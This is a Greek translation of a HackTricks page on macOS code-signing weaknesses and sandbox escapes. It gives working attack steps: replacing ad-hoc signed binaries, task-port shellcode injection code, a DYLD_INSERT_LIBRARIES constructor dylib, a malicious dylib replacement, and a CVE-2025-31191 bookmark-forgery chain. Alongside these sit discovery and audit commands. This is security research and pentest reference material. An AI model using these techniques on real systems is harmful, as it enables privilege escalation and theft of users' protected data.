# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Αδυναμίες υπογραφής κώδικα στο macOS και παρακάμψεις του Sandbox

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Δυαδικά αρχεία με ad-hoc υπογραφή

### <span class="translation-source-anchor" id="basic-information"></span>Βασικές πληροφορίες

Η **ad-hoc υπογραφή** (`CS_ADHOC`) δημιουργεί υπογραφή κώδικα **χωρίς αλυσίδα πιστοποιητικών**. Εξακολουθεί να κατακερματίζει τον υπογεγραμμένο κώδικα, επομένως η επικύρωση μπορεί να εντοπίσει τροποποιήσεις, αλλά δεν παρέχει ταυτότητα προγραμματιστή που να μπορεί να επαληθεύσει κάποιο άλλο στοιχείο. Η αντικατάσταση και η εκ νέου υπογραφή του εκτελέσιμου αρχείου δημιουργούν διαφορετικό CodeDirectory/CDHash.<sup>[[1]](#references)[[4]](#references)</sup>

Σε Mac με Apple Silicon, όλα τα εκτελέσιμα αρχεία απαιτούν τουλάχιστον ad-hoc υπογραφή. Αυτό σημαίνει ότι θα συναντήσετε ad-hoc υπογραφές σε πολλά εργαλεία ανάπτυξης, πακέτα Homebrew και βοηθητικά προγράμματα τρίτων.

### <span class="translation-source-anchor" id="why-this-matters"></span>Γιατί έχει σημασία

- **Δεν υπάρχει επαληθεύσιμη ταυτότητα υπογράφοντος** — οι έλεγχοι που δέχονται μόνο μια διαδρομή, κατάσταση ad-hoc ή μη δεσμευμένο αναγνωριστικό δεν μπορούν να εξακριβώσουν ποιος δημιούργησε το δυαδικό αρχείο.
- Τα δυαδικά αρχεία τρίτων με ad-hoc υπογραφή σε **προνομιακές θέσεις** (FDA, δαίμονες, βοηθητικά προγράμματα) αποτελούν στόχους υψηλής προτεραιότητας όταν το αρχείο τους ή κάποιος γονικός κατάλογος είναι εγγράψιμος.
- Ένας έλεγχος CDHash, designated-requirement ή TCC που βασίζεται σε requirement **εντοπίζει** την αντικατάσταση. Μια πολιτική που βασίζεται στη διαδρομή ενδέχεται να μην την εντοπίσει· εξετάστε το πραγματικό requirement και ελέγξτε ξανά την εκχώρηση αντί να θεωρείτε δεδομένο ότι παραμένει μετά την εκ νέου υπογραφή.

### <span class="translation-source-anchor" id="discovery"></span>Εντοπισμός

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Επίθεση: Αντικατάσταση δυαδικού αρχείου

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Διεργασίες με δυνατότητα αποσφαλμάτωσης (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Βασικές πληροφορίες

Το entitlement **`com.apple.security.get-task-allow`** (ή η σημαία `CS_GET_TASK_ALLOW`) επιτρέπει σε εξουσιοδοτημένο εργαλείο αποσφαλμάτωσης να αποκτήσει τη θύρα εργασίας της διεργασίας, ακόμη κι όταν το Hardened Runtime κανονικά θα το απέτρεπε. Ένα επιτυχημένο εργαλείο αποσφαλμάτωσης μπορεί να διαβάσει τη μνήμη, να τροποποιήσει καταχωρητές, να εισαγάγει κώδικα και να ελέγξει την εκτέλεση.<sup>[[3]](#references)</sup>

Αυτό προορίζεται **μόνο για εκδόσεις ανάπτυξης**. Ωστόσο, ορισμένα δυαδικά αρχεία τρίτων διατίθενται με αυτό το entitlement σε εκδόσεις παραγωγής.

> [!CAUTION]
> Ένα δυαδικό αρχείο παραγωγής με `get-task-allow` αποτελεί ισχυρό μέσο εκμετάλλευσης. Τα `taskgated`, η ταυτότητα του καλούντος, το sandboxing, τα entitlements εργαλείων αποσφαλμάτωσης και η εξουσιοδότηση Developer Tools εξακολουθούν να επηρεάζουν το αν ένας συγκεκριμένος πελάτης μπορεί να αποκτήσει τη θύρα εργασίας· δοκιμάστε τόσο με `lldb`/`debugserver` όσο και με το προβλεπόμενο εργαλείο εισαγωγής. Μόλις επιτευχθεί η σύνδεση, ο εισαγόμενος κώδικας εκτελείται με τα entitlements, τις εκχωρήσεις TCC και το πλαίσιο ασφαλείας του στόχου.

### <span class="translation-source-anchor" id="discovery-1"></span>Εντοπισμός

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Επίθεση: Εισαγωγή μέσω θύρας εργασίας

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Χωρίς επικύρωση βιβλιοθηκών + περιβάλλον DYLD

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Απενεργοποίηση επικύρωσης βιβλιοθηκών κατά την εκτέλεση

Το ιδιωτικό δικαίωμα **`com.apple.private.security.clear-library-validation`** δεν απενεργοποιεί την επικύρωση βιβλιοθηκών κατά την εκκίνηση της διεργασίας. Αντίθετα, επιτρέπει στη διεργασία να καλέσει την `csops(..., CS_OPS_CLEAR_LV, ...)` στον εαυτό της κατά την εκτέλεση. Στη συνέχεια, το XNU εκκαθαρίζει τα `CS_REQUIRE_LV | CS_FORCED_LV`, εφόσον ο καλών έχει το δικαίωμα και πληροί τους πρόσθετους ελέγχους του χειριστή. Κατά συνέπεια, μια διεργασία μπορεί να καταστεί κατάλληλος στόχος για εισαγωγή βιβλιοθήκης μόνο αφού φτάσει στη διαδρομή κώδικα που εκκαθαρίζει την επικύρωση βιβλιοθηκών.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Ο επικίνδυνος συνδυασμός

Όταν ένα δυαδικό αρχείο έχει **και τα δύο**:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (φορτώνει οποιοδήποτε dylib)
- `com.apple.security.cs.allow-dyld-environment-variables` (δέχεται μεταβλητές περιβάλλοντος DYLD)

Αυτός ο συνδυασμός είναι ιδιαίτερα κατάλληλος για εισαγωγή κώδικα, επειδή το Hardened Runtime επιτρέπει τόσο τη μη έμπιστη βιβλιοθήκη όσο και τη μεταβλητή περιβάλλοντος DYLD. Το περιβάλλον εκκίνησης μπορεί και πάλι να αφαιρεί τις μεταβλητές DYLD (για παράδειγμα, σε προστατευμένες διαδρομές ή διαδρομές εκτέλεσης με αυξημένα προνόμια), επομένως επαληθεύστε την ακριβή κλήση αντί να θεωρείτε ότι το ζεύγος δικαιωμάτων ισχύει άνευ όρων.

### <span class="translation-source-anchor" id="discovery-2"></span>Εντοπισμός

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Επίθεση: εισαγωγή μέσω DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Προσωρινές εξαιρέσεις Sandbox

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Πώς αποδυναμώνουν το Sandbox

Οι προσωρινές εξαιρέσεις Sandbox (`com.apple.security.temporary-exception.*`) δημιουργούν κενά στο App Sandbox:<sup>[[2]](#references)</sup>

| Εξαίρεση | Τι επιτρέπει |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Σύνδεση σε υπηρεσίες XPC/Mach σε όλο το σύστημα |
| `temporary-exception.files.absolute-path.read-write` | Ανάγνωση/εγγραφή αρχείων εκτός του περιέκτη της εφαρμογής |
| `temporary-exception.iokit-user-client-class` | Άνοιγμα συνδέσεων πελάτη χρήστη IOKit |
| `temporary-exception.shared-preference.read-only` | Ανάγνωση των προτιμήσεων άλλων εφαρμογών |
| `temporary-exception.files.home-relative-path.read-write` | Πρόσβαση σε διαδρομές σχετικές με το `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Εξαιρέσεις Mach-Lookup = πρωτόγονο διαφυγής από το Sandbox

Η πιο επικίνδυνη εξαίρεση είναι το **mach-lookup** — επιτρέπει σε μια εφαρμογή περιορισμένη σε sandbox να επικοινωνεί με δαίμονες με αυξημένα δικαιώματα:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Επίθεση: Διαφυγή από το sandbox μέσω Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Οι έλεγχοι υπογραφής κώδικα δεν διασφαλίζουν την ακεραιότητα του πελάτη XPC

Μια υπηρεσία XPC μπορεί να επαληθεύσει μια σύνδεση εξάγοντας την κατάσταση υπογραφής κώδικα από το διακριτικό ελέγχου και αποδεχόμενη ένα Apple **δυαδικό αρχείο πλατφόρμας** ή έναν πελάτη που διαθέτει `CS_REQUIRE_LV`/`CS_FORCED_LV`. Αυτοί οι έλεγχοι περιγράφουν το εκτελέσιμο αρχείο και επιλεγμένες σημαίες διεργασίας· δεν αποδεικνύουν ότι ο τρέχων χώρος διευθύνσεων περιέχει μόνο έμπιστο κώδικα. Έρευνα σε υπηρεσίες ImageCapture έδειξε ότι ένα δυαδικό αρχείο της Apple με δυνατότητα έγχυσης, όπως το `/bin/ls`, μπορούσε να φορτώσει μια dylib του εισβολέα μέσω του `DYLD_INSERT_LIBRARIES` και κατόπιν να συνδεθεί ως πελάτης πλατφόρμας. Ένας επακόλουθος έλεγχος για σημαίες επικύρωσης βιβλιοθηκών παρακάμφθηκε επίσης, προτού η Apple τροποποιήσει την υπηρεσία ώστε να απαιτεί το ιδιωτικό δικαίωμα εξουσιοδότησής της στο macOS 15.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Ροή εργασιών επιθετικού ελέγχου

1. Αντίστροφη μηχανική του `listener:shouldAcceptNewConnection:` (ή του αντίστοιχου χειριστή XPC χαμηλού επιπέδου) και εντοπισμός αποφάσεων που βασίζονται αποκλειστικά στα `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` ή `CS_FORCED_LV`.
2. Καταγράψτε τους πελάτες με υπογραφή Apple που μπορούν να επικοινωνήσουν με το πρωτόκολλο και, στη συνέχεια, εξετάστε το Hardened Runtime και τα δικαιώματα. Η υπογραφή πλατφόρμας από μόνη της δεν αποδεικνύει ότι αποκλείεται η έγχυση μέσω DYLD.
3. Δοκιμάστε τον υποψήφιο στο **στοχευμένο build του macOS**. Αν φορτωθεί μια dylib κατασκευαστή, δημιουργήστε τη σύνδεση με την υπηρεσία από αυτόν τον κατασκευαστή, ώστε το διακριτικό ελέγχου να ανήκει στην αποδεκτή διεργασία πλατφόρμας.
4. Επαναλάβετε τη δοκιμή για κάθε επιδιόρθωση προμηθευτή: η προσθήκη ακόμη μιας μεταβλητής σημαίας κατάστασης διεργασίας στην ίδια απόφαση εξουσιοδότησης ενδέχεται να μην εξαλείψει το πρωτογενές πρόβλημα του παραπλανημένου ενδιάμεσου.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> Η συμπεριφορά του DYLD, η πολιτική AMFI και οι έλεγχοι από την πλευρά της υπηρεσίας αλλάζουν μεταξύ των εκδόσεων macOS. Η αποτυχία σε έναν πλήρως ενημερωμένο κεντρικό υπολογιστή δεν αποδεικνύει ότι η ίδια αλυσίδα αποτυγχάνει και στην ευάλωτη έκδοση.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Πλαστογράφηση σελιδοδεικτών με περιορισμό ασφαλείας (CVE-2025-31191)

Οι σελιδοδείκτες με περιορισμό ασφαλείας διατηρούν την επιλογή αρχείου ενός χρήστη μεταξύ εκκινήσεων. Μια επέκταση sandbox συνδέεται με την εκκίνηση, οπότε το `ScopedBookmarkAgent` την επικυρώνει και δημιουργεί έναν μακρόβιο σελιδοδείκτη που έχει πιστοποιηθεί με HMAC· όταν η εφαρμογή παρουσιάσει αργότερα αυτόν τον σελιδοδείκτη, ο agent τον επικυρώνει και εκδίδει μια νέα επέκταση sandbox. Το μυστικό υπογραφής αποθηκεύεται στην αλυσίδα κλειδιών σύνδεσης και ένα κλειδί ανά εφαρμογή παράγεται με βάση το αναγνωριστικό πακέτου.<sup>[[7]](#references)</sup>

Στα επηρεαζόμενα συστήματα, η ACL της αλυσίδας κλειδιών εμπόδιζε μια μη έμπιστη διεργασία να **διαβάσει** το μυστικό `com.apple.scopedbookmarksagent.xpc`, αλλά δεν εμπόδιζε τη διαγραφή του. Μια παραβιασμένη εφαρμογή περιορισμένη σε sandbox μπορούσε να αντικαταστήσει το στοιχείο με γνωστό μυστικό και ACL υπό τον έλεγχο του εισβολέα, να παράγει το κλειδί HMAC για τη συγκεκριμένη εφαρμογή, να πλαστογραφήσει εγγραφές στο plist σελιδοδεικτών του εγγράψιμου κοντέινερ και να ζητήσει από το `ScopedBookmarkAgent` να τις ανταλλάξει με επεκτάσεις πρόσβασης σε αρχεία. Έτσι, κάθε εφαρμογή περιορισμένη σε sandbox που χρησιμοποιούσε σελιδοδείκτες με περιορισμό ασφαλείας μπορούσε να αποτελέσει πιθανό τρόπο διαφυγής από το sandbox με αυθαίρετη πρόσβαση σε αρχεία, χωρίς να απαιτείται πρόσθετη αλληλεπίδραση με τον επιλογέα αρχείων. Η Apple διόρθωσε το πρόβλημα στις ενημερώσεις ασφαλείας της 31ης Μαρτίου 2025.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Διαλογή και αλυσίδα επίθεσης

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Η ακολουθία εκμετάλλευσης σε έναν ευάλωτο κεντρικό υπολογιστή είναι η εξής:

1. Αποκτήστε εκτέλεση κώδικα μέσα σε μια εφαρμογή περιορισμένη σε sandbox που χρησιμοποιεί μόνιμους σελιδοδείκτες με περιορισμό ασφαλείας.
2. Αντικαταστήστε το στοιχείο υπογραφής της κλειδοθήκης του agent με ένα γνωστό μυστικό και ένα επιτρεπτικό ACL.
3. Υπολογίστε το `HMAC-SHA256(key=known_secret, data=bundle_id)` και δημιουργήστε πλαστό σελιδοδείκτη για μια χρήσιμη διαδρομή στον εγγράψιμο χώρο αποθήκευσης σελιδοδεικτών της εφαρμογής.
4. Ενεργοποιήστε τη συνήθη διαδρομή επίλυσης σελιδοδεικτών της εφαρμογής, ώστε το `ScopedBookmarkAgent` να επιστρέψει μια επέκταση sandbox.
5. Χρησιμοποιήστε τη νέα πρόσβαση σε αρχεία για να αντικαταστήσετε έναν στόχο εκτέλεσης ή δεδομένων εκτός sandbox, στον οποίο έχει πρόσβαση αυτός ο χρήστης.

Πρόκειται για **τεχνική που αφορά διορθωμένες εκδόσεις**: χρησιμοποιήστε την για να κατανοήσετε το όριο εμπιστοσύνης και να αξιολογήσετε μη διορθωμένα συστήματα, όχι ως παραδοχή για τις τρέχουσες εκδόσεις. Για τις τρέχουσες δοκιμές, επικεντρωθείτε στην ανάλυση σελιδοδεικτών, στη σύνδεση ταυτότητας, στον κύκλο ζωής των στοιχείων κλειδοθήκης και στη συμπεριφορά σύγχυσης ρόλων γύρω από τον agent.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Ιδιωτικά δικαιώματα Apple

### <span class="translation-source-anchor" id="what-they-are"></span>Τι είναι

Τα δικαιώματα με πρόθεμα `com.apple.private.*` προσδιορίζουν ιδιωτικές δυνατότητες. **Μην συμπεραίνετε ότι η εταιρική υπογραφή, το MDM ή η διανομή εκτός App Store παρέχουν εξουσιοδότηση για τη χρήση τους.** Στο macOS, τα περιορισμένα δικαιώματα απαιτούν εξουσιοδότηση σε ένα προφίλ παροχής· ορισμένα δημόσια δικαιώματα App Sandbox και Hardened Runtime δεν έχουν περιορισμούς. Ένα κλειδί που εμφανίζεται από το `codesign` αποτελεί δήλωση, όχι απόδειξη ότι το προφίλ παροχής εξουσιοδοτεί τη χρήση του ή ότι μια προστατευμένη λειτουργία θα πετύχει.<sup>[[8]](#references)</sup>

Ανατρέξτε στον [κατάλογο επικίνδυνων δικαιωμάτων](macos-dangerous-entitlements.md) για τις προϋποθέσεις που αφορούν κάθε δυνατότητα και για τη διάκριση ανάμεσα στα δικαιώματα της πλευράς του προγράμματος εντοπισμού σφαλμάτων και της πλευράς του στόχου.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Επικίνδυνα ιδιωτικά δικαιώματα

| Δικαίωμα πρόσβασης | Δυνατότητα |
|---|---|
| `com.apple.private.tcc.manager` | Πλήρης ανάγνωση/εγγραφή της βάσης δεδομένων TCC |
| `com.apple.private.tcc.allow` | Πρόσβαση σε συγκεκριμένες υπηρεσίες TCC |
| `com.apple.private.security.no-sandbox` | Εκτέλεση χωρίς sandbox |
| `com.apple.private.iokit` | Άμεση πρόσβαση σε προγράμματα οδήγησης IOKit |
| `com.apple.private.kernel.\*` | Πρόσβαση στη διεπαφή του πυρήνα |
| `com.apple.private.xpc.launchd.job-label` | Εγγραφή/διαχείριση εργασιών launchd |
| `com.apple.rootless.install` | Εγγραφή σε διαδρομές που προστατεύονται από το SIP |

### <span class="translation-source-anchor" id="discovery-3"></span>Εντοπισμός

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Προσαρμοσμένα προφίλ Sandbox (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Τι είναι

Τα δυαδικά αρχεία μπορούν να διανέμονται με **προσαρμοσμένα προφίλ sandbox** γραμμένα σε SBPL (Seatbelt Profile Language). Αυτά τα προφίλ μπορεί να είναι πιο περιοριστικά Ή **πιο επιτρεπτικά** από το προεπιλεγμένο App Sandbox.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Έλεγχος προσαρμοσμένων προφίλ

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Εγγράψιμες διαδρομές βιβλιοθηκών

### <span class="translation-source-anchor" id="what-they-are-2"></span>Τι είναι

Όταν ένα δυαδικό αρχείο φορτώνει μια δυναμική βιβλιοθήκη από μια διαδρομή στην οποία ο τρέχων χρήστης μπορεί να **εγγράψει**, η βιβλιοθήκη μπορεί να αντικατασταθεί με κακόβουλο κώδικα.

### <span class="translation-source-anchor" id="discovery-4"></span>Εντοπισμός

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Επίθεση: Αντικατάσταση Dylib

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Apple Developer — Οδηγός υπογραφής κώδικα](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Περιβάλλον απομόνωσης εφαρμογών](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Δικαιώματα](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (λειτουργίες `CS_OPS_*` και `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (χειριστής `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Μια νέα εποχή παραβιάσεων του macOS Sandbox: Εξερεύνηση μιας παραγνωρισμένης επιφάνειας επίθεσης και αποκάλυψη 10+ νέων ευπαθειών](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Ανάλυση του CVE-2025-31191: Παράκαμψη του sandbox του macOS μέσω σελιδοδεικτών με περιορισμό ασφαλείας](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Μέσα στην υπογραφή κώδικα: Προφίλ παροχής](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
